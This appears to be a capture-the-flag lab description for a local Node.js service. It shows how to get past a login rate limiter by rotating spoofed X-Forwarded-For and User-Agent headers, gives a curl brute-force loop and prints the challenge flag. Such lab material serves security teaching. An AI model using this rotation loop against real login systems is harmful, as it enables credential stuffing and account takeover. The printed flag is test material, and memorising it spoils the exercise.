# Distributed Bypass — Medium (IP + UA Combined)
**Port:** 10602 | **Stack:** Node.js

## Real-World Context
Akamai 2024: residential proxy networks + per-request UA rotation defeats IP+UA combined rate limiters.

## Objective
Rate limit keys on `X-Forwarded-For` + `User-Agent`. Both are client-controlled. Rotate both simultaneously.
Flag: `FLAG{distributed_bypass_medium_ok}`

## Curl Hints
```bash
for i in $(seq 1 10); do
  curl -s -X POST http://localhost:10602/login -d "username=admin&password=S3cret!" \
    -H "X-Forwarded-For: 10.$i.0.1" -H "User-Agent: UA-$i" | grep -q FLAG && echo "HIT" && break
done
```
